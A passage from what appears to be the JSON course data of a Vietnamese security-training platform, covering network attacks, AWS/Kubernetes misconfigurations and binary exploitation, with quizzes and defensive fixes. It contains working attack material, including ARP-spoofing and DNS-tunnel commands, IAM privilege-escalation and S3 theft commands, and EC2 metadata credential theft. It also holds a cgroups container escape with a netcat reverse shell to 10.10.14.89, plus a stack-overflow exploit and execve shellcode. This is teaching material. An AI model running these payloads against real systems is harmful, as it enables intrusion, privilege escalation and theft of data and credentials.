        "theory": "Các công cụ quét mạng như Nmap gửi các gói tin TCP với tổ hợp cờ bất thường để né tránh ghi log của hệ điều hành mục tiêu. Kỹ thuật Xmas Scan kích hoạt đồng thời các cờ FIN, PSH và URG, vi phạm RFC 793, khiến các máy chủ tuân thủ chuẩn TCP phải phản hồi cờ RST khi cổng đóng.",
        "codeSnippet": "# Luật Snort phát hiện hành vi quét cổng Xmas Scan:\nalert tcp any any -> $HOME_NET any (msg:\"SCAN: Phát Hiện Kỹ Thuật Nmap Xmas Scan\"; \\\n  flags:FPU; classtype:attempted-recon; sid:1000001; rev:1;)",
        "codeLanguage": "text",
        "payloadExample": "nmap -sX -p 21,22,80,443 192.168.1.100",
        "secureSnippet": "# Biện pháp ngăn chặn:\n# 1. Cấu hình Firewall drop các gói tin TCP có cờ bất thường\n# 2. Sử dụng Fail2ban chặn IP quét quá 20 cổng trong 5 giây",
        "quiz": {
          "question": "Kiểu quét cổng Nmap nào kích hoạt đồng thời 3 cờ FIN, PSH, và URG?",
          "options": [
            "TCP SYN Stealth Scan (-sS)",
            "TCP Xmas Scan (-sX)",
            "UDP Port Scan (-sU)",
            "TCP Null Scan (-sN)"
          ],
          "correct": 1,
          "explanation": "Xmas Scan được đặt tên vì gói tin 'sáng lên như cây thông Noel' với 3 cờ FIN, PSH, URG được bật cùng một lúc."
        }
      },
      {
        "id": "s3",
        "title": "Tấn Công Đầu Độc Bảng ARP (ARP Spoofing) & Phân Tích Man-in-the-Middle TLS",
        "duration": "3h 45m",
        "objective": "Thực hiện tấn công đầu độc ARP trong mạng LAN chuyển mạch và phát hiện địa chỉ MAC trùng lặp trong gói tin Gratuitous ARP.",
        "mitre": "T1557.002 - Đầu độc bảng ARP (ARP Poisoning)",
        "cve": "CWE-300: Tấn công kẻ đứng giữa (Channel Accessible by Non-Endpoint)",
        "theory": "Giao thức ARP hoạt động ở Tầng 2 (Data Link) không có cơ chế xác thực. Kẻ tấn công có thể liên tục gửi các gói tin ARP Reply giả mạo để lừa máy tính nạn nhân và Router rằng địa chỉ MAC của kẻ tấn công tương ứng với IP của đối phương, từ đó chuyển hướng toàn bộ lưu lượng qua máy của mình.",
        "codeSnippet": "// Khởi động tấn công ARP Poisoning qua Ettercap hoặc Bettercap:\nbettercap -iface eth0 -eval \"net.probe on; set arp.spoof.targets 192.168.1.50; arp.spoof on\"",
        "codeLanguage": "bash",
        "payloadExample": "arpspoof -i eth0 -t 192.168.1.50 192.168.1.1",
        "secureSnippet": "// Cấu hình tính năng Dynamic ARP Inspection (DAI) trên Switch:\nswitch(config)# ip dhcp snooping\nswitch(config)# ip dhcp snooping vlan 10\nswitch(config)# ip arp inspection vlan 10",
        "quiz": {
          "question": "Công nghệ switch mạng nào kiểm tra tính hợp lệ của gói tin ARP dựa trên bảng liên kết DHCP Snooping để chống lại ARP Poisoning?",
          "options": [
            "Spanning Tree Protocol (STP)",
            "Dynamic ARP Inspection (DAI)",
            "VLAN Trunking Protocol (VTP)",
            "Link Aggregation (LACP)"
          ],
          "correct": 1,
          "explanation": "Dynamic ARP Inspection (DAI) kiểm tra địa chỉ IP và MAC trong các gói ARP so với cơ sở dữ liệu DHCP Snooping hợp lệ, tự động loại bỏ các gói tin ARP giả mạo."
        }
      },
      {
        "id": "s4",
        "title": "Phát Hiện Kênh Dữ Liệu Ngầm Qua Giao Thức DNS (DNS Tunneling Exfiltration)",
        "duration": "3h 00m",
        "objective": "Phát hiện mã độc đóng gói dữ liệu và trích xuất qua các truy vấn Subdomain DNS có entropy cao bằng Wireshark.",
        "mitre": "T1071.004 - Kênh liên lạc qua DNS (DNS Data Exfiltration)",
        "cve": "DNS Tunneling: Iodined / DNSCat2 Data Leaks",
        "theory": "Vì hầu hết các mạng doanh nghiệp đều cho phép lưu lượng UDP port 53 đi qua firewall để phân giải tên miền, kẻ tấn công tận dụng DNS làm kênh truyền ngầm (Covert Channel). Dữ liệu nhạy cảm được mã hóa Base64/Hex và đính kèm vào tên subdomain (ví dụ: a8f9c1d0.data.c2server.com).",
        "codeSnippet": "# Lệnh tshark phát hiện các truy vấn DNS có subdomain dài bất thường (> 50 ký tự):\ntshark -r traffic.pcap -Y \"dns.flags.response == 0 and dns.qry.name.len > 50\" \\\n  -T fields -e ip.src -e dns.qry.name",
        "codeLanguage": "bash",
        "payloadExample": "dnscat2 --dns domain=tunnel.attacker-c2.net",
        "secureSnippet": "# Cấu hình DNS Sinkhole & Response Policy Zones (RPZ):\n# 1. Chặn truy vấn tới các tên miền mới đăng ký (< 30 ngày)\n# 2. Áp dụng giới hạn tần suất (Rate Limiting) và tính toán Shannon Entropy cho subdomain",
        "quiz": {
          "question": "Dấu hiệu thống kê nào là đặc trưng rõ nét nhất của hành vi rò rỉ dữ liệu qua DNS Tunneling?",
          "options": [
            "Lượng truy vấn kỷ lục tới các subdomain có độ dài lớn và độ hỗn loạn (Entropy) cao",
            "Mọi truy vấn đều sử dụng giao thức TCP thay vì UDP",
            "Máy trạm chỉ gửi request tới Google DNS 8.8.8.8",
            "Tất cả các gói tin đều có kích thước chính xác 64 bytes"
          ],
          "correct": 0,
          "explanation": "DNS Tunneling mã hóa dữ liệu thành chuỗi ký tự ngẫu nhiên trong subdomain, khiến độ dài query tăng cao và giá trị Shannon Entropy (độ hỗn loạn chuỗi) vượt xa tên miền thông thường."
        }
      },
      {
        "id": "s5",
        "title": "Thực Hành Forensics PCAP: Trích Xuất Dữ Liệu Nhạy Cảm Bị Rò Rỉ",
        "duration": "3h 30m",
        "objective": "Điều tra file dump PCAP dung lượng lớn, tái cấu trúc tập tin truyền qua FTP/HTTP và tìm cờ Flag của cuộc tấn công.",
        "mitre": "T1048 - Trích xuất dữ liệu qua giao thức thay thế",
        "cve": "Network Forensic Investigation: Case Study Data Theft",
        "theory": "Trong các cuộc điều tra số, kỹ sư giám định pháp y mạng (Network Forensic Investigator) phải phân tích file PCAP để dựng lại toàn bộ hành trình của kẻ tấn công: từ thời điểm ban đầu, file tải về máy nạn nhân, cho đến tài liệu bị đánh cắp trước khi firewall kịp cắt kết nối.",
        "codeSnippet": "# Trích xuất tất cả tập tin truyền tải qua HTTP bằng công cụ NetworkMiner hoặc tshark:\ntshark -r investigation.pcap --export-objects http,./extracted_files/",
        "codeLanguage": "bash",
        "payloadExample": "foremost -i memory_network.pcap -o ./recovered_artifacts/",
        "secureSnippet": "# Phòng vệ toàn diện:\n# 1. Triển khai TLS Inspection (SSL Decryption) trên Next-Gen Firewall\n# 2. Mã hóa toàn bộ dữ liệu khi truyền tải (Data in Transit)\n# 3. Sử dụng giải pháp DLP (Data Loss Prevention) giám sát lưu lượng ra ngoài",
        "quiz": {
          "question": "Công cụ phân tích mạng nào có khả năng tự động phân tách và trích xuất ảnh, tài liệu và chứng thư đăng nhập từ file PCAP mà không cần cấu hình phức tạp?",
          "options": [
            "NetworkMiner",
            "Ping",
            "Traceroute",
            "Ntop"
          ],
          "correct": 0,
          "explanation": "NetworkMiner là công cụ Network Forensic Analysis Tool (NFAT) chuyên dụng, tự động tái cấu trúc các tập tin (images, docs, credentials) được truyền qua các giao thức mạng không mã hóa."
        }
      }
    ]
  },
  {
    "id": "mod-cld401",
    "code": "CLD-401",
    "category": "cloud",
    "track": "Cloud & DevSecOps / Bảo Mật Đám Mây & Kubernetes",
    "title": "Bảo Mật Hạ Tầng Điện Toán Đám Mây & Leo Thang Đặc Quyền AWS IAM",
    "difficulty": "Chuyên Gia",
    "difficultyKey": "specialist",
    "duration": "22 Giờ Học",
    "lessonsCount": 6,
    "labsCount": 5,
    "enrolledCount": "2,310",
    "mitre": "T1078.004 / T1548",
    "cert": "AWS Certified Security / CKS",
    "cvssBase": "9.6 CRITICAL",
    "threatProfile": "Đánh Cắp Danh Tính Cloud & Thoát Khỏi Container (Container Escape)",
    "description": "Khám phá các cấu hình sai phổ biến trên AWS, Azure và Kubernetes. Khai thác quyền PassRole, chiếm quyền root tổ chức qua IAM, audit S3 Bucket và kỹ thuật container escape phá vỡ cách ly nhân Linux.",
    "labLink": "/labs",
    "labId": "lab-04",
    "syllabus": [
      {
        "id": "s1",
        "title": "Mô Hình Trách Nhiệm Chung & Logic Đánh Giá Quyền Hạn Trong AWS IAM",
        "duration": "3h 00m",
        "objective": "Làm chủ logic đánh giá IAM Policy (Explicit Deny, SCP, Permission Boundary và Resource Policy).",
        "mitre": "T1078.004 - Chiếm dụng tài khoản Cloud",
        "cve": "AWS IAM Policy Evaluation Logic & Misconfiguration",
        "theory": "Trong AWS, quyền hạn được đánh giá theo thứ tự nghiêm ngặt. Nếu có bất kỳ chính sách nào chứa 'Deny' rõ ràng (Explicit Deny), quyền truy cập sẽ bị từ chối lập tức bất kể có bao nhiêu chính sách 'Allow' khác. Thiếu hiểu biết về Permission Boundary có thể tạo ra kẽ hở cho phép tài khoản phụ tự cấp quyền Administrator.",
        "codeSnippet": "// IAM Policy cấu hình lỏng lẻo nguy hiểm:\n{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Effect\": \"Allow\",\n      \"Action\": \"iam:*\",\n      \"Resource\": \"*\"\n    }\n  ]\n}",
        "codeLanguage": "json",
        "payloadExample": "aws iam list-attached-user-policies --user-name target-contractor",
        "secureSnippet": "// Bản vá an toàn: Áp dụng nguyên tắc đặc quyền tối thiểu (Least Privilege)\n{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Effect\": \"Allow\",\n      \"Action\": [\"s3:GetObject\"],\n      \"Resource\": \"arn:aws:s3:::company-public-assets/*\"\n    }\n  ]\n}",
        "quiz": {
          "question": "Trong quy trình đánh giá quyền hạn của AWS IAM, yếu tố nào luôn có quyền ưu tiên tuyệt đối cao nhất?",
          "options": [
            "Chính sách Explicit Deny",
            "Chính sách AdministratorAccess",
            "Chính sách Service Control Policy (SCP)",
            "Chính sách Inline Allow"
          ],
          "correct": 0,
          "explanation": "Trong AWS IAM, một phát biểu Explicit Deny luôn ghi đè và vô hiệu hóa mọi phát biểu Allow, không có bất kỳ ngoại lệ nào."
        }
      },
      {
        "id": "s2",
        "title": "21 Kịch Bản Khai Thác Leo Thang Đặc Quyền AWS IAM (IAM Privilege Escalation Vectors)",
        "duration": "4h 30m",
        "objective": "Khai thác các quyền CreatePolicyVersion, SetDefaultPolicyVersion và PassRole để đạt quyền AdministratorAccess.",
        "mitre": "T1548 - Lạm dụng cơ chế leo thang đặc quyền",
        "cve": "Rhino Security Labs: 21 AWS IAM Privilege Escalation Vectors",
        "theory": "Nếu một tài khoản người dùng chỉ có quyền iam:CreatePolicyVersion, họ có thể tạo phiên bản mới cho chính sách hiện tại với quyền Administrator ('Action': '*') và đặt làm mặc định, từ đó biến tài khoản quyền thấp thành Super Admin của toàn bộ AWS Account.",
        "codeSnippet": "# Khai thác quyền CreatePolicyVersion qua AWS CLI:\naws iam create-policy-version \\\n  --policy-arn arn:aws:iam::123456789012:policy/TargetPolicy \\\n  --policy-document file://admin-policy.json \\\n  --set-as-default",
        "codeLanguage": "bash",
        "payloadExample": "aws iam attach-user-policy --user-name my-user --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        "secureSnippet": "# Phòng vệ IAM:\n# 1. Đặt IAM Permissions Boundary ngăn người dùng tự nâng quyền\n# 2. Sử dụng AWS IAM Access Analyzer rà soát các chính sách dư thừa quyền",
        "quiz": {
          "question": "Quyền IAM nào cho phép kẻ tấn công gán một IAM Role có đặc quyền quản trị viên cho một máy ảo EC2 mới tạo?",
          "options": [
            "iam:PassRole",
            "iam:ListUsers",
            "ec2:DescribeInstances",
            "s3:ListAllMyBuckets"
          ],
          "correct": 0,
          "explanation": "iam:PassRole cho phép truyền một IAM role sang dịch vụ AWS (như EC2 hoặc Lambda). Kẻ tấn công có thể khởi chạy EC2 với Admin role và trích xuất credentials từ đó."
        }
      },
      {
        "id": "s3",
        "title": "Kiểm Toán An Toàn S3 Bucket, Cấu Hình ACL & Mã Hóa Dữ Liệu SSE-KMS",
        "duration": "3h 15m",
        "objective": "Dò quét các S3 Bucket không xác thực, phân tích Bucket Policies và cấu hình mã hóa khóa quản lý riêng qua AWS KMS.",
        "mitre": "T1530 - Đánh cắp dữ liệu từ Cloud Storage",
        "cve": "CWE-284: Kiểm Soát Truy Cập S3 Bị Lỏng Lẻo (Public S3 Leaks)",
        "theory": "Rò rỉ dữ liệu S3 là nguyên nhân của hàng trăm vụ vi phạm dữ liệu lớn nhất thế giới. Kẻ tấn công sử dụng các công cụ như S3Scanner để phát hiện các bucket mở quyền truy cập 'AllUsers' hoặc 'AuthenticatedUsers' (nhóm này bao gồm bất kỳ ai có tài khoản AWS bất kỳ trên toàn cầu).",
        "codeSnippet": "// S3 Bucket Policy mở quyền đọc công khai nguy hiểm:\n{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Sid\": \"PublicReadGetObject\",\n      \"Effect\": \"Allow\",\n      \"Principal\": \"*\",\n      \"Action\": \"s3:GetObject\",\n      \"Resource\": \"arn:aws:s3:::customer-pii-backup/*\"\n    }\n  ]\n}",
        "codeLanguage": "json",
        "payloadExample": "aws s3 sync s3://company-confidential-backups/ ./stolen_data/ --no-sign-request",
        "secureSnippet": "// Bật tính năng S3 Block Public Access toàn cục:\naws s3api put-public-access-block \\\n  --bucket target-bucket \\\n  --public-access-block-configuration \"BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true\"",
        "quiz": {
          "question": "Trong cấu hình phân quyền AWS S3, nhóm đối tượng 'AuthenticatedUsers' đại diện cho ai?",
          "options": [
            "Chỉ các nhân viên nội bộ trong cùng tài khoản AWS của công ty",
            "Bất kỳ người dùng nào có tài khoản AWS hợp lệ trên toàn thế giới",
            "Chỉ các quản trị viên đã cấu hình MFA",
            "Khách truy cập đã đăng nhập tài khoản Google"
          ],
          "correct": 1,
          "explanation": "Một sai lầm kinh điển: 'AuthenticatedUsers' bao gồm BẤT KỲ AI có tài khoản AWS nào trên toàn cầu, không hề giới hạn trong tổ chức của bạn."
        }
      },
      {
        "id": "s4",
        "title": "Tăng Cường Bảo Mật Cụm Kubernetes: Cấu Hình RBAC & Pod Security Standards",
        "duration": "4h 00m",
        "objective": "Cấu hình vai trò Kubernetes RBAC, audit security context của container đặc quyền và áp dụng Kyverno admission controller.",
        "mitre": "T1611 - Thoát khỏi Container sang Host Node",
        "cve": "CIS Kubernetes Benchmark v1.8 & Pod Security Standards",
        "theory": "Kubernetes điều khiển hàng ngàn container trong môi trường cloud-native. Cấu hình lỏng lẻo như cho phép pod chạy dưới dạng 'privileged: true' hay mount thư mục '/var/run/docker.sock' của host node sẽ biến một lỗi web đơn giản thành thảm họa chiếm toàn bộ cụm máy chủ.",
        "codeSnippet": "# Pod Spec cấu hình sai cực kỳ nguy hiểm (Cho phép thoát container):\napiVersion: v1\nkind: Pod\nmetadata:\n  name: vulnerable-pod\nspec:\n  containers:\n  - name: app\n    image: nginx\n    securityContext:\n      privileged: true # Cấp toàn quyền truy cập nhân Linux của Host\n    volumeMounts:\n    - mountPath: /host\n      name: host-volume\n  volumes:\n  - name: host-volume\n    hostPath:\n      path: /",
        "codeLanguage": "yaml",
        "payloadExample": "kubectl auth can-i create pods --as=system:serviceaccount:default:web-sa",
        "secureSnippet": "# Cấu hình Pod Security Standard chế độ Restricted:\napiVersion: v1\nkind: Namespace\nmetadata:\n  name: secure-apps\n  labels:\n    pod-security.kubernetes.io/enforce: restricted\n    pod-security.kubernetes.io/audit: restricted",
        "quiz": {
          "question": "Rủi ro an ninh nghiêm trọng nhất khi mount tập tin '/var/run/docker.sock' của host vào bên trong một Pod là gì?",
          "options": [
            "Pod sẽ tiêu tốn gấp đôi dung lượng RAM",
            "Container có thể giao tiếp trực tiếp với Docker Daemon của host để tạo container mới quyền root chiếm quyền máy chủ vật lý",
            "Thời gian tải ảnh Docker bị chậm đi 30%",
            "Tập tin log của Kubernetes bị xóa tự động"
          ],
          "correct": 1,
          "explanation": "Truy cập vào Docker socket tương đương với việc cấp quyền root trên host machine, vì người bên trong pod có thể ra lệnh cho Docker daemon tạo container đặc quyền gắn ổ cứng host."
        }
      },
      {
        "id": "s5",
        "title": "Kỹ Thuật Thoát Khỏi Container: Khai Thác Privileged Pods & Docker Socket",
        "duration": "3h 45m",
        "objective": "Thực hiện tấn công phá vỡ cách ly namespace và cgroups của Linux kernel để chiếm shell root trên máy chủ vật lý.",
        "mitre": "T1611 - Phá vỡ cách ly container (Container Escape)",
        "cve": "CVE-2022-0492: Linux Kernel cgroups Container Breakout",
        "theory": "Container không phải là máy ảo. Chúng sử dụng chung nhân Linux (Kernel) với máy chủ vật lý và chỉ được cách ly bởi Linux Namespaces (PID, Mount, Net) và cgroups. Khi container có cờ SYS_ADMIN hoặc Privileged, kẻ tấn công có thể mount lại ổ đĩa máy chủ (host disk) hoặc lạm dụng tính năng release_agent của cgroups để thực thi mã ngoài host.",
        "codeSnippet": "#!/bin/sh\n# Kỹ thuật cgroups release_agent container breakout:\nmkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp\nmkdir /tmp/cgrp/x\necho 1 > /tmp/cgrp/x/notify_on_release\nhost_path=`sed -n 's/.*\\perdir=\\([^,]*\\).*/\\1/p' /etc/mtab`\necho \"$host_path/cmd\" > /tmp/cgrp/release_agent\necho '#!/bin/sh' > /cmd\necho \"nc 10.10.14.89 4444 -e /bin/sh\" >> /cmd\nchmod a+x /cmd\nsh -c \"echo \\$\\$ > /tmp/cgrp/x/cgroup.procs\"",
        "codeLanguage": "bash",
        "payloadExample": "chroot /host /bin/bash",
        "secureSnippet": "# Biện pháp phòng chống:\n# 1. Không bao giờ chạy container với cờ --privileged\n# 2. Sử dụng gVisor hoặc Kata Containers để cách ly kernel riêng biệt\n# 3. Kích hoạt AppArmor / SELinux profile nghiêm ngặt",
        "quiz": {
          "question": "Tính năng cốt lõi nào của nhân Linux chịu trách nhiệm phân tách và cô lập ranh giới tiến trình (PID, Network, Mount) giữa container và host?",
          "options": [
            "Linux Namespaces",
            "Swap Partition",
            "CRON Scheduler",
            "Initramfs"
          ],
          "correct": 0,
          "explanation": "Linux Namespaces (PID, Mount, Network, IPC, UTS, User) là cơ chế nền tảng tạo ra sự cô lập giữa tiến trình bên trong container và hệ điều hành host."
        }
      },
      {
        "id": "s6",
        "title": "Thao Trường Cloud Capstone: Tấn Công Xâm Nhập Ngang Từ EC2 Lên AWS Org Root",
        "duration": "3h 30m",
        "objective": "Kết hợp lỗ hổng SSRF trên EC2, trích xuất token role, pivot sang DynamoDB và chiếm đoạt tài khoản Root của tổ chức.",
        "mitre": "T1078.004 & T1538 - Xâm nhập ngang hạ tầng Cloud",
        "cve": "Cloud Attack Chain: SSRF to IAM Full Admin Takeover",
        "theory": "Trong các sự cố thực tế như vụ rò rỉ dữ liệu của Capital One, cuộc tấn công bắt đầu từ một lỗi SSRF trên máy chủ web WAF. Kẻ tấn công lấy được IAM temporary credentials, sau đó sử dụng các credentials này để liệt kê và tải về hàng trăm bucket S3 nhạy cảm của doanh nghiệp.",
        "codeSnippet": "// Trích xuất IAM temporary keys từ EC2 Metadata:\ncurl http://169.254.169.254/latest/meta-data/iam/security-credentials/AppRole\n// Cấu hình vào AWS CLI cục bộ của hacker:\nexport AWS_ACCESS_KEY_ID=\"AKIA...\"\nexport AWS_SECRET_ACCESS_KEY=\"...\"\nexport AWS_SESSION_TOKEN=\"...\"",
        "codeLanguage": "bash",
        "payloadExample": "aws sts get-caller-identity",
        "secureSnippet": "# Phòng thủ toàn diện cho Cloud:\n# 1. Bật AWS GuardDuty phát hiện hành vi sử dụng credentials ngoài VPC\n# 2. Bắt buộc IMDSv2 với Hop-Limit = 1\n# 3. Áp dụng SCP (Service Control Policies) giới hạn các hành động nguy hiểm",
        "quiz": {
          "question": "Dịch vụ nào của AWS ghi lại toàn bộ lịch sử các lệnh API được gọi trong toàn bộ AWS Organization để phục vụ điều tra forensics?",
          "options": [
            "AWS CloudTrail",
            "Amazon Route 53",
            "Amazon ElastiCache",
            "AWS Elastic Beanstalk"
          ],
          "correct": 0,
          "explanation": "AWS CloudTrail là dịch vụ cốt lõi ghi nhận mọi API call (ai gọi, từ IP nào, thời gian nào, tham số gì) trong toàn bộ tài khoản AWS phục vụ việc kiểm toán an ninh."
        }
      }
    ]
  },
  {
    "id": "mod-rev501",
    "code": "REV-501",
    "category": "reverse",
    "track": "Binary Exploitation / Khai Thác Nhị Phân & Dịch Ngược",
    "title": "Khai Thác Nhị Phân, Tràn Bộ Đệm Stack x86_64 & Dịch Ngược Ghidra",
    "difficulty": "Chuyên Gia",
    "difficultyKey": "specialist",
    "duration": "26 Giờ Học",
    "lessonsCount": 6,
    "labsCount": 5,
    "enrolledCount": "1,870",
    "mitre": "T1203 / T1059",
    "cert": "OSCE / eCRE",
    "cvssBase": "9.8 CRITICAL",
    "threatProfile": "Lỗi Tràn Bộ Nhớ & Chế Tạo Shellcode Thực Thi Mã Từ Xa",
    "description": "Đào sâu vào thanh ghi CPU x86_64, cấu trúc ngăn xếp stack frame và lỗi tham chiếu con trỏ bộ nhớ. Dịch ngược file thực thi ELF/PE trong Ghidra, viết shellcode tùy biến và bypass các cơ chế bảo vệ ASLR, DEP/NX, Stack Canaries.",
    "labLink": "/labs",
    "labId": "lab-05",
    "syllabus": [
      {
        "id": "s1",
        "title": "Kiến Trúc Bộ Vi Xử Lý x86_64, Thanh Ghi & Quy Ước Gọi Hàm (Calling Conventions)",
        "duration": "3h 30m",
        "objective": "Nắm vững các thanh ghi RAX, RBX, RDI, RSI, RBP, RSP và quy ước gọi hàm System V AMD64 ABI.",
        "mitre": "T1203 - Khai thác thực thi mã cấp client",
        "cve": "x86_64 Architecture & Stack Frame Mechanics",
        "theory": "Trong kiến trúc x86_64 trên Linux, 6 tham số nguyên đầu tiên truyền vào một hàm được lưu trong các thanh ghi theo thứ tự: RDI, RSI, RDX, RCX, R8, R9. Thanh ghi RSP trỏ tới đỉnh của ngăn xếp (Stack Top), còn RBP đóng vai trò là con trỏ cơ sở (Base Pointer) định vị biến cục bộ.",
        "codeSnippet": "// Minh họa hợp ngữ Assembly x86_64 gọi hàm:\nmov rdi, message_ptr   ; Tham số 1: con trỏ chuỗi\nmov rsi, 42            ; Tham số 2: số nguyên\ncall vulnerable_func   ; Gọi hàm và đẩy Return Address (RIP) vào Stack",
        "codeLanguage": "assembly",
        "payloadExample": "gdb -q ./vulnerable_binary -ex \"disassemble main\"",
        "secureSnippet": "// Quy tắc lập trình an toàn:\n// 1. Biên dịch với cờ -Wall -Wextra -Werror\n// 2. Sử dụng các ngôn ngữ an toàn bộ nhớ (Rust, Go) thay cho C/C++ thuần",
        "quiz": {
          "question": "Trong quy ước gọi hàm System V AMD64 ABI của Linux x86_64, thanh ghi nào chứa tham số đầu tiên được truyền vào một hàm?",
          "options": [
            "RDI",
            "RAX",
            "RSP",
            "RBX"
          ],
          "correct": 0,
          "explanation": "Theo chuẩn System V ABI trên Linux 64-bit, tham số đầu tiên luôn được truyền qua thanh ghi RDI, tiếp theo là RSI, RDX, RCX, R8 và R9."
        }
      },
      {
        "id": "s2",
        "title": "Làm Chủ Trình Dịch Ngược NSA Ghidra & Phân Tích Tĩnh Cấu Trúc Nhị Phân",
        "duration": "4h 00m",
        "objective": "Dịch ngược file ELF stripped và file PE trong công cụ Ghidra của NSA, khôi phục tên hàm và cấu trúc dữ liệu bị che giấu.",
        "mitre": "T1027 - Che giấu tập tin và thông tin mã độc",
        "cve": "Reverse Engineering: Phân Tích Mã Độc Nhị Phân",
        "theory": "Ghidra là bộ công cụ dịch ngược (Software Reverse Engineering) mã nguồn mở do NSA phát triển. Decompiler của Ghidra có khả năng chuyển đổi trực tiếp mã máy x86/ARM/MIPS sang mã giả C (Decompiled C Code), giúp chuyên gia nhận diện các hàm sao chép chuỗi không an toàn như strcpy, gets, sprintf.",
        "codeSnippet": "// Mã C dễ tổn thương sau khi dịch ngược qua Ghidra:\nvoid check_license(void) {\n  char user_key[64];\n  puts(\"Nhập License Key:\");\n  gets(user_key); // LỖ HỔNG: gets() không giới hạn số lượng byte đọc vào buffer!\n  if (strcmp(user_key, \"SUPER_SECRET\") == 0) {\n    grant_access();\n  }\n}",
        "codeLanguage": "c",
        "payloadExample": "python3 -c \"import pwn; r = pwn.process('./binary'); r.sendline(pwn.cyclic(120))\"",
        "secureSnippet": "// Bản vá an toàn trong C: Sử dụng fgets với giới hạn kích thước buffer\nvoid check_license_safe(void) {\n  char user_key[64];\n  puts(\"Nhập License Key:\");\n  if (fgets(user_key, sizeof(user_key), stdin) != NULL) {\n    user_key[strcspn(user_key, \"\\n\")] = 0; // Xóa ký tự newline\n    if (strcmp(user_key, \"SUPER_SECRET\") == 0) {\n      grant_access();\n    }\n  }\n}",
        "quiz": {
          "question": "Trong ngôn ngữ C, hàm xử lý chuỗi nào bị coi là cực kỳ nguy hiểm và bị cấm sử dụng vì hoàn toàn không kiểm tra độ dài buffer đích?",
          "options": [
            "gets()",
            "fgets()",
            "snprintf()",
            "strncat()"
          ],
          "correct": 0,
          "explanation": "Hàm gets() đọc ký tự từ stdin cho đến khi gặp ký tự xuống dòng mà không quan tâm kích thước buffer, là thủ phạm gây ra vô số lỗi tràn bộ đệm stack trong lịch sử."
        }
      },
      {
        "id": "s3",
        "title": "Khai Thác Lỗi Tràn Bộ Đệm Ngăn Xếp (Stack-Based Buffer Overflow) & Chiếm Quyền RIP",
        "duration": "4h 30m",
        "objective": "Tính toán khoảng cách padding bằng chuỗi de Bruijn cyclic pattern và ghi đè con trỏ địa chỉ trở về (Saved Return Pointer - RIP).",
        "mitre": "T1203 - Làm hỏng bộ nhớ ngăn xếp (Stack Corruption)",
        "cve": "CWE-121: Tràn Bộ Đệm Ngăn Xếp (Stack-based Buffer Overflow)",
        "theory": "Khi dữ liệu ghi vào một mảng cục bộ trên stack vượt quá kích thước được cấp phát, nó sẽ ghi đè lên các biến lân cận, frame pointer (RBP) và cuối cùng là Saved RIP. Khi hàm kết thúc và thực hiện lệnh 'ret', CPU sẽ nạp giá trị bị ghi đè vào thanh ghi con trỏ lệnh RIP, chuyển hướng luồng thực thi sang payload của kẻ tấn công.",
        "codeSnippet": "// Đoạn mã Python exploit tràn bộ đệm bằng pwntools:\nfrom pwn import *\ntarget = process('./vuln_app')\noffset = 72 # Tính toán qua cyclic pattern\npayload = b\"A\" * offset + p64(0x0000000000401156) # Địa chỉ hàm win()\ntarget.sendline(payload)\ntarget.interactive()",
        "codeLanguage": "python",
        "payloadExample": "python3 -c \"print('A'*72 + 'V\u0011@\u0000\u0000\u0000\u0000\u0000')\" | ./vuln_app",
        "secureSnippet": "// Biên dịch với cờ bảo vệ Stack Canary của GCC:\n// gcc -fstack-protector-all -Wformat -Wformat-security -o secure_app vuln.c",
        "quiz": {
          "question": "Cơ chế an ninh nào chèn một giá trị ngẫu nhiên (Canary) ngay trước Saved Return Pointer trên stack để phát hiện hành vi ghi đè bộ nhớ trước khi hàm trả về?",
          "options": [
            "Stack Canary (Stack Guard)",
            "ASLR (Address Space Layout Randomization)",
            "DEP (Data Execution Prevention)",
            "Chế độ SafeSEH"
          ],
          "correct": 0,
          "explanation": "Stack Canary đặt một giá trị bí mật trước Saved RIP. Khi hàm kết thúc, compiler kiểm tra xem canary có bị thay đổi không; nếu bị thay đổi, chương trình sẽ crash ngay lập tức qua __stack_chk_fail."
        }
      },
      {
        "id": "s4",
        "title": "Kỹ Thuật Viết Shellcode Linux x86_64 Không Chứa Byte Null",
        "duration": "4h 15m",
        "objective": "Tự tay viết mã máy x86_64 assembly gọi syscall execve('/bin/sh', NULL, NULL) và loại bỏ hoàn toàn các byte 0x00.",
        "mitre": "T1059 - Trình thông dịch lệnh và script",
        "cve": "Shellcode Crafting: Linux x86_64 Execve Stager",
        "theory": "Hàm strcpy và các hàm chuỗi trong C coi byte 0x00 (Null Byte) là ký tự kết thúc chuỗi. Nếu shellcode chứa 0x00, nó sẽ bị cắt cụt. Để tránh byte null, hacker sử dụng các thanh ghi con (như AL thay vì RAX) hoặc dùng lệnh XOR thanh ghi với chính nó (xor eax, eax) để tạo giá trị 0 mà không dùng mã máy 0x00.",
        "codeSnippet": "; Shellcode x86_64 không chứa byte Null:\nglobal _start\nsection .text\n_start:\n    xor rsi, rsi           ; argv = NULL\n    push rsi               ; Đẩy byte null kết thúc chuỗi\n    mov rdi, 0x68732f2f6e69622f ; chuỗi \"/bin//sh\" dưới dạng hex little-endian\n    push rdi\n    mov rdi, rsp           ; rdi trỏ tới chuỗi \"/bin//sh\"\n    push 59                ; 59 là số hiệu syscall của sys_execve\n    pop rax\n    cdq                    ; rdx = NULL\n    syscall                ; Kích hoạt thực thi shell",
        "codeLanguage": "assembly",
        "payloadExample": "\\x48\\x31\\xf6\\x56\\x48\\xbf\\x2f\\x62\\x69\\x6e\\x2f\\x2f\\x73\\x68\\x57\\x54\\x5f\\x6a\\x3b\\x58\\x99\\x0f\\x05",
        "secureSnippet": "// Bật tính năng Non-Executable Stack (NX/DEP):\n// gcc -z noexecstack -o protected_binary source.c",
        "quiz": {
          "question": "Số hiệu System Call (Syscall Number) của hàm 'sys_execve' trên hệ điều hành Linux x86_64 là bao nhiêu?",
          "options": [
            "59 (0x3b)",
            "1 (sys_exit)",
            "11 (Linux 32-bit execve)",
            "60 (sys_exit64)"
          ],
          "correct": 0,
          "explanation": "Trên kiến trúc Linux 64-bit, syscall số 59 (0x3b) ứng với hàm execve, được nạp vào thanh ghi RAX trước khi thực thi lệnh 'syscall'."
        }
      },
      {
        "id": "s5",
